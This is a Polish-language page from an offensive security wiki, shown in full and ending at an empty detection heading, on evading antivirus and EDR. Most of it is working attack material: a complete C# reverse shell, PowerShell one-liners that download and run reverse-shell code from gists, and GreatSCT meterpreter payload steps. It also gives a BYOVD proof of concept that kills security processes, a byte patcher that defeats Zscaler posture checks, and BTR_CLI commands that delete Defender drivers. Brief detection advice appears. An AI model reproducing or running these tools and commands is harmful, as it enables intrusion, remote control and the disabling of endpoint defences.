### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Mostkowanie C# wasm32 z x64 Win32

Nie jest to przezroczysta rekompilacja. NativeAOT-WASI nie obsługuje niektórych funkcji BCL przeznaczonych dla systemu Windows lub zmienia ich działanie, a gość wasm32 zwykle przydziela czterobajtowe pola wskaźników, podczas gdy API x64 może zwracać wskaźniki ośmiobajtowe. WasmForge rozwiązuje oba problemy za pomocą następujących wygenerowanych warstw:<sup>[[44]](#references)</sup>

1. Patcher źródłowy koryguje różnice semantyczne specyficzne dla AOT i przekierowuje nieobsługiwane wywołania dotyczące rejestru, potoków, WMI, tożsamości, usług katalogowych, wersji plików, LSA i podobnych funkcji do funkcji pomocniczych `Wf*`.
2. Skaner P/Invoke generuje mapowania `DirectPInvoke` dla NativeAOT, dzięki czemu wywołania `[DllImport]` są wiązane z połączonymi symbolami mostka C, zamiast dynamicznie ładować zadeklarowaną bibliotekę DLL wewnątrz środowiska gościa.
3. Wskaźniki wskazujące na hosta mają w C# typ `ulong`, a w C — `uint64_t`. Ogólny dyspozytor przekazuje wywołanie do procedury obsługi Win32 po stronie hosta; `out8_mask` oznacza rzeczywiste ośmiobajtowe pola wyjściowe, których górne połówki należy zachować. W przypadku nieoznaczonych danych wyjściowych w formacie wasm32 stosuje się ochronę przez migawkę i przywracanie, aby zapis x64 nie uszkodził sąsiednich czterech bajtów.
4. Dedykowane mostki hosta obsługują operacje, które nie pasują do ogólnego przekazywania wywołań systemowych, takie jak dostęp LSA do pamięci podręcznej biletów, operacje Kerberos/BCrypt ze strukturyzowanymi wynikami, ruch TCP do KDC oraz zapytania LDAP.

Na przykład opakowanie dla `version.dll!VerQueryValueW` przekazuje cztery adresy hosta i ustawia bity 2 i 3 (`0xC`), ponieważ wskaźnik wartości i długość to ośmiobajtowe pola wyjściowe. Samo opakowanie pozostaje ogólne i przekazuje nazwę biblioteki DLL, nazwę eksportu, argumenty oraz maskę do `wf_call_v2`; host wykonuje translację wskaźników i wywołuje natywne API.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Ograniczenia i punkty wykrywania

Kod intensywnie wykorzystujący refleksję, dynamiczne ładowanie zestawów, dowolne natywne wywołania zwrotne oraz złożone struktury x64 zwracane do pamięci WASM nadal mogą wymagać poprawek dla poszczególnych narzędzi lub całkowicie nie działać. Ogólne gniazda WASI Preview 2 mogą również trafiać do atrap, które nic nie robią, dlatego obsługiwane narzędzia korzystają z podstawianych procedur hosta specyficznych dla danego protokołu. Każde polecenie należy zweryfikować względem kompilacji natywnej, zamiast zakładać pełną zgodność funkcji.<sup>[[44]](#references)[[45]](#references)</sup>

Ta technika zmienia ślady telemetryczne, zamiast czynić ładunek niewidocznym. Wykrywanie może skupić się na pliku PE zawierającym moduł WASM lub tworzącym go w pamięci, zachowaniu środowiska uruchomieniowego przypominającego Wazero, nietypowym przydzielaniu i kopiowaniu pamięci hosta/gościa, ogólnym bezpośrednim przekazywaniu wywołań Win32, anomaliach podpisywania i zasobów PE, a także na wynikowych wywołaniach API i ruchu sieciowym. Braku zdarzeń ładowania CLR, AMSI lub .NET ETW nie należy więc traktować jako dowodu, że proces jest nieszkodliwy.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Używanie innych języków programowania

Jak zaproponowano w [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), możliwe jest wykonywanie złośliwego kodu w innych językach, zapewniając zaatakowanej maszynie dostęp **do środowiska interpretera zainstalowanego na udziale SMB kontrolowanym przez atakującego**.

Zapewniając dostęp do plików binarnych interpretera i środowiska na udziale SMB, można **wykonywać dowolny kod w tych językach w pamięci** zaatakowanej maszyny.

Z repozytorium wynika, że Defender nadal skanuje skrypty, ale wykorzystując Go, Javę, PHP itp., zyskujemy **większą elastyczność w omijaniu sygnatur statycznych**. Testy z losowymi, nieobfuskowanymi skryptami powłoki zwrotnej w tych językach zakończyły się powodzeniem.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Ponowne hostowanie WebAssembly w celu uniknięcia analizy statycznej

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## TokenStomping

Token stomping manipuluje tokenem dostępu produktu zabezpieczającego, takiego jak EDR lub antywirus. Ograniczenie uprawnień tokenu może pozwolić procesowi działać, a jednocześnie uniemożliwić mu przeprowadzanie uprzywilejowanych inspekcji lub działań naprawczych.

Aby temu zapobiec, system Windows mógłby **uniemożliwiać procesom zewnętrznym** uzyskiwanie uchwytów do tokenów procesów zabezpieczających.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Korzystanie z zaufanego oprogramowania

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Pulpit zdalny Chrome

Jak opisano w [**tym wpisie na blogu**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), łatwo jest po prostu wdrożyć Chrome Remote Desktop na komputerze ofiary, a następnie przejąć go za jego pomocą i utrzymać dostęp:<sup>[[35]](#references)</sup>
1. Pobierz z https://remotedesktop.google.com/, kliknij „Set up via SSH”, a następnie kliknij plik MSI dla systemu Windows, aby go pobrać.
2. Uruchom instalator po cichu na komputerze ofiary (wymagane uprawnienia administratora): `msiexec /i chromeremotedesktophost.msi /qn`
3. Wróć na stronę Chrome Remote Desktop i kliknij „Dalej”. Kreator poprosi o autoryzację; kliknij przycisk „Authorize”, aby kontynuować.
4. Wykonaj podane polecenie, wprowadzając wymagane zmiany: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (parametr `--pin` ustawia kod PIN bez użycia interfejsu graficznego).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Zaawansowane techniki unikania wykrycia

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

Unikanie wykrycia to bardzo złożony temat. Czasami trzeba uwzględnić wiele różnych źródeł telemetrii w jednym systemie, dlatego w dojrzałych środowiskach całkowite uniknięcie wykrycia jest praktycznie niemożliwe.

Każde środowisko, z którym będziesz mieć do czynienia, ma swoje mocne i słabe strony.

Gorąco zachęcam do obejrzenia tego wystąpienia [@ATTL4S](https://twitter.com/DaniLJ94), aby poznać podstawy bardziej zaawansowanych technik unikania wykrycia.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

To również świetne wystąpienie [@mariuszbit](https://twitter.com/mariuszbit) na temat wielowarstwowego unikania wykrycia.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Starsze techniki**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Sprawdź, które części Defender uznaje za złośliwe**

Możesz użyć narzędzia [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck), które będzie **usuwać fragmenty pliku binarnego** , aż **ustali, którą jego część Defender** uznaje za złośliwą, i wskaże ją.\
Innym narzędziem, które robi **to samo, jest** [**avred**](https://github.com/dobin/avred); usługę udostępnia też otwarta witryna pod adresem [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Serwer Telnet**

Do Windows 10 każdy system Windows zawierał **serwer Telnet** , który można było zainstalować (jako administrator), wykonując:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Ustaw, aby **uruchamiał się** przy starcie systemu, a następnie **uruchom** go teraz:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Zmień port Telnetu** (dla ukrycia) i wyłącz zaporę:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Pobierz z: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (potrzebne są pliki binarne, a nie instalator)

**NA HOŚCIE**: Uruchom _**winvnc.exe**_ i skonfiguruj serwer:

- Włącz opcję _Disable TrayIcon_
- Ustaw hasło w polu _VNC Password_
- Ustaw hasło w _Hasło tylko do odczytu_

Następnie przenieś plik binarny _**winvnc.exe**_ oraz **nowo** utworzony plik _**UltraVNC.ini**_ do wnętrza **ofiary**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Połączenie zwrotne**

**Atakujący** powinien **uruchomić na** swoim **hoście** plik binarny `vncviewer.exe -listen 5900`, aby był **przygotowany** do odebrania zwrotnego **połączenia VNC**. Następnie na komputerze **ofiary**: Uruchom demona winvnc poleceniem `winvnc.exe -run` i uruchom `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**OSTRZEŻENIE:** Aby zachować niewidoczność, nie wolno robić kilku rzeczy

- Nie uruchamiaj `winvnc`, jeśli już działa, bo wywołasz [wyskakujące okno](https://i.imgur.com/1SROTTl.png). Sprawdź, czy jest uruchomiony, za pomocą `tasklist | findstr winvnc`
- Nie uruchamiaj `winvnc` bez pliku `UltraVNC.ini` w tym samym katalogu, bo spowoduje to otwarcie [okna konfiguracji](https://i.imgur.com/rfMQWcf.png)
- Nie uruchamiaj `winvnc -h`, aby uzyskać pomoc, bo wywołasz [wyskakujące okno](https://i.imgur.com/oc18wcu.png)

### GreatSCT

Pobierz z: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

W GreatSCT:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Teraz **uruchom nasłuchujący moduł** poleceniem `msfconsole -r file.rc` i **wykonaj** **ładunek XML** za pomocą:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Obecny program Defender bardzo szybko zakończy proces.**

Informacje o zadaniach MSBuild ładowanych ze wstępnie skompilowanej biblioteki DLL .NET zamiast kompilowanych w tekście znajdziesz w artykule [Wstępnie skompilowane zadania .NET MSBuild](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Kompilowanie własnej powłoki zwrotnej

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Pierwsza powłoka zwrotna w C#

Skompiluj go poleceniem:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Użyj jej za pomocą:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>Kompilator C#

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Automatyczne pobieranie i uruchamianie:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Lista zaciemniaczy kodu C#: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Przykład użycia Pythona do tworzenia wstrzykiwaczy:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Inne narzędzia

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Więcej

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Wykorzystanie własnego podatnego sterownika (BYOVD) – wyłączanie AV/EDR z poziomu jądra

Storm-2603 wykorzystał niewielkie narzędzie konsolowe o nazwie **Antivirus Terminator** , aby wyłączyć zabezpieczenia punktów końcowych przed zrzuceniem ransomware. Narzędzie dostarcza **własny, podatny, ale podpisany sterownik** i wykorzystuje go do wykonywania uprzywilejowanych operacji jądra, których nie mogą zablokować nawet usługi antywirusowe Protected-Process-Light (PPL).<sup>[[12]](#references)</sup>

Najważniejsze wnioski
1. **Podpisany sterownik**: Plik zapisywany na dysku to `ServiceMouse.sys`, ale jego zawartość stanowi legalnie podpisany sterownik `AToolsKrnl64.sys` z pakietu „System In-Depth Analysis Toolkit” firmy Antiy Labs. Ponieważ sterownik ma prawidłowy podpis firmy Microsoft, zostaje załadowany nawet wtedy, gdy włączone jest wymuszanie podpisów sterowników (DSE).
2. **Instalacja usługi**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   Pierwszy wiersz rejestruje sterownik jako **usługę jądra** , a drugi uruchamia go, dzięki czemu obiekt `\\.\ServiceMouse` staje się dostępny z poziomu trybu użytkownika.
3. **Kody IOCTL udostępniane przez sterownik**
   | Kod IOCTL | Możliwość                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Zakończenie dowolnego procesu na podstawie PID (używane do zamykania usług Defender/EDR) |
   | `0x990000D0` | Usunięcie dowolnego pliku z dysku |
   | `0x990001D0` | Wyładowanie sterownika i usunięcie usługi |

   Minimalny kod weryfikujący koncepcję w C:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Dlaczego to działa**: BYOVD całkowicie omija zabezpieczenia trybu użytkownika; kod wykonywany w jądrze może otwierać *chronione* procesy, kończyć je lub manipulować obiektami jądra, niezależnie od PPL/PP, ELAM czy innych funkcji ochronnych.

Wykrywanie / ograniczanie skutków
•  Włącz listę blokowanych podatnych sterowników firmy Microsoft (`HVCI`, `Smart App Control`), aby system Windows odmówił załadowania `AToolsKrnl64.sys`.
•  Monitoruj tworzenie nowych usług *jądra* i zgłaszaj alerty, gdy sterownik zostanie załadowany z katalogu z prawem zapisu dla wszystkich albo nie znajduje się na liście dozwolonych.
•  Monitoruj uchwyty trybu użytkownika do niestandardowych obiektów urządzeń, po których następują podejrzane wywołania `DeviceIoControl`.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Omijanie kontroli stanu urządzenia Zscaler Client Connector przez modyfikowanie plików binarnych na dysku

**Client Connector** firmy Zscaler stosuje lokalnie reguły dotyczące stanu urządzenia i polega na mechanizmie RPC systemu Windows, aby przekazywać wyniki innym komponentom. Dwie słabe decyzje projektowe umożliwiają całkowite obejście zabezpieczeń:

1. Ocena stanu zabezpieczeń odbywa się **w całości po stronie klienta** (na serwer wysyłana jest wartość logiczna).
2. Wewnętrzne punkty końcowe RPC sprawdzają jedynie, czy łączący się plik wykonywalny jest **podpisany przez Zscaler** (za pomocą `WinVerifyTrust`).<sup>[[11]](#references)</sup>

**Łatając cztery podpisane pliki binarne na dysku** , można unieszkodliwić oba mechanizmy:

| Binarne | Oryginalna logika po załataniu | Wynik |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Zawsze zwraca `1`, więc każdy test wypada pomyślnie |
| `ZSAService.exe` | Wywołanie pośrednie `WinVerifyTrust` | Zastąpiono instrukcjami NOP ⇒ dowolny proces (nawet niepodpisany) może połączyć się z potokami RPC |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Zastąpiono przez `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Kontrole integralności tunelu | Pomijane |

Fragment minimalnego programu łatającego:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Po zastąpieniu oryginalnych plików i ponownym uruchomieniu stosu usług:

* **Wszystkie** kontrole stanu zabezpieczeń wyświetlają status **zielony/prawidłowy**.
* Niepodpisane lub zmodyfikowane pliki binarne mogą otwierać punkty końcowe RPC oparte na nazwanych potokach (np. `\\RPC Control\\ZSATrayManager_talk_to_me`).
* Zainfekowany host uzyskuje nieograniczony dostęp do sieci wewnętrznej określonej przez zasady Zscaler.

To studium przypadku pokazuje, jak kilka zmian bajtów wystarczy, by obejść decyzje o zaufaniu podejmowane wyłącznie po stronie klienta oraz proste kontrole podpisów.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Nadużycie zaufanych funkcji Microsoft Defendera `BTR.sys`

Sterownik **usuwania podczas rozruchu** programu Defender stanowi użyteczny kontrprzykład dla klasycznego BYOVD. `BTR.sys` to legalny, podpisany przez Microsoft komponent naprawczy, który nie zawiera błędu uszkodzenia pamięci ani interfejsu IOCTL; po uzyskaniu dostępu administratora i uprawnienia `SeLoadDriverPrivilege` operator może zamiast tego sfałszować prywatną transakcję naprawczą sterownika i uzyskać przewidziane operacje na plikach i rejestrze w Ring-0. Jest to **mechanizm neutralizacji AV/EDR po przejęciu systemu, a nie uzyskiwania początkowego dostępu ani eskalacji uprawnień**, a sterownik można wydobyć z zasobu `MpEngine.dll` `BOOTTIMETOOL` znajdującego się na samym przejętym komputerze, zamiast importować rzucający się w oczy sterownik innej firmy.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Przygotowanie jednorazowego sterownika

Defender zwykle zrzuca zasób jako plik o losowej nazwie `[a-z]{8}.sys` i rejestruje usługę jądra o podobnej nazwie. `DriverEntry` odczytuje wartość `Args` usługi, otwiera wskazany alternatywny strumień danych NTFS, odszyfrowuje i weryfikuje listę działań, zapisuje informacje zwrotne i po pomyślnym wykonaniu zwraca `0xC0000056` (`STATUS_DELETE_PENDING`), dzięki czemu sterownik zostaje wyładowany, zamiast pozostać załadowany. Sfałszowana usługa ma następujące charakterystyczne wartości.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Strumień `:changelist` zawiera jeden blob zaszyfrowany algorytmem RC4. Analizowane kompilacje ponownie używają stałego klucza 256-bajtowego, więc szyfrowanie nie stanowi granicy autoryzacji. Prawidłowy tekst jawny zawiera 24-bajtowy nagłówek globalny (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, CRC nagłówka i identyfikator transakcji wyprowadzony z ładunku), po którym następuje zakończona znakiem NUL ścieżka sprzężenia zwrotnego w formacie UTF-16 oraz dowolna liczba elementów. Każdy element ma 16-bajtowy nagłówek (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) oraz dane zależne od działania, zakończone **dokładnie czterema bajtami NUL**. Każdy nagłówek i obszar danych są sprawdzane osobno przy użyciu wielomianu CRC-32 `0xEDB88320`, stanu początkowego `0xFFFFFFFF` i **bez końcowego XOR** (`~CRC32`); stan CRC jest resetowany dla każdego obszaru.<sup>[[36]](#references)[[37]](#references)</sup>

Akceptowane identyfikatory działań udostępniają następujące funkcje prymitywne jądra.<sup>[[36]](#references)[[37]](#references)</sup>

| ID | Dane elementu | Wynik |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Usunięcie pliku, w tym pliku zablokowanego |
| 2 | `[UTF-16 path]` | Usunięcie pustego katalogu |
| 3 | `[Flags][source][destination]` | Przeniesienie pliku do wybranej przez atakującego chronionej ścieżki; puste miejsce docelowe oznacza usunięcie |
| 4 | `[Flags][key path]` | Rekurencyjne usunięcie klucza rejestru |
| 5 | `[Flags][key path + "\\" + value]` | Usunięcie wartości rejestru |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Utworzenie/zaktualizowanie wartości rejestru i utworzenie brakujących ścieżek kluczy |

W przypadku działań 5 i 6 separatorem klucza/wartości w przesyłanych danych są **dwa kolejne ukośniki odwrotne**; ścieżka sformatowana zgodnie ze zwyczajową konwencją nie zostanie poprawnie podzielona. Plik sprzężenia zwrotnego w większości odzwierciedla żądanie, ale pierwsze cztery bajty danych każdego elementu stają się jego wynikowym `NTSTATUS`. W przypadku działań 1 i 2, które nie mają początkowego pola flag, BTR przesuwa ścieżkę do czterech zarezerwowanych bajtów końcowych, aby zrobić miejsce na ten status.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>Przepływ pracy `BTR_CLI` i okno wczesnego rozruchu

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) realizuje cały łańcuch: wyodrębnia `BTR.sys` z lokalnej instalacji Defendera, tworzy `<random>.sys:changelist` i strumień sprzężenia zwrotnego, szereguje połączone działania, oblicza sumy kontrolne i szyfruje je, bezpośrednio tworzy klucz rejestru usługi, a następnie wywołuje `NtLoadDriver` dla `-trigger now` lub pozostawia sterownik jako uruchamiany przy starcie systemu w przypadku `-trigger boot`. Bezpośrednie przygotowanie wpisów rejestru omija standardową ścieżkę SCM `CreateServiceW`, dlatego **nie** powoduje wygenerowania zdarzenia instalacji usługi o identyfikatorze 7045. Artefakty uruchamiane podczas rozruchu można później usunąć za pomocą `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` nie jest użyteczne, ponieważ BTR wykonuje operacje wejścia/wyjścia na plikach z poziomu `DriverEntry`, zanim stos pamięci masowej i łącze `SystemRoot` będą gotowe. Ustawienie `Start=1` wraz z grupą o wysokim priorytecie `Boot Bus Extender` powoduje uruchomienie w fazie 1: NTFS jest już dostępny, ale wiele sterowników zabezpieczeń uruchamianych wraz z systemem oraz usług EDR działających w trybie użytkownika nie zostało jeszcze zainicjowanych. Filtry uruchamiane podczas rozruchu, takie jak `WdFilter`, mogą być już załadowane, jednak BTR może usunąć ich pliki binarne lub konfigurację usługi przed następnym uruchomieniem, a także usunąć pliki wykonywalne usług, zanim uruchomi je SCM. ELAM nie eliminuje tej luki, ponieważ BTR działa po ocenie sterowników rozruchowych i ma prawidłowy podpis firmy Microsoft.<sup>[[36]](#references)</sup>

Wiele działań wykonuje się w ramach jednej transakcji. PoC dodaje na początku działanie 1 dla ścieżki `\SystemRoot\Temp\BootClean.log` zakodowanej na stałe: BTR tworzy ten plik dziennika, następnie realizuje własne żądanie usunięcia i usuwa go przed wyładowaniem. Ogranicza to ilość pozostawionych śladów, a umieszczenie informacji zwrotnej w `<random>.sys:<random>.dat` pozwala usunąć sterownik i oba strumienie jednocześnie.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Korelacje o wysokiej wartości detekcyjnej

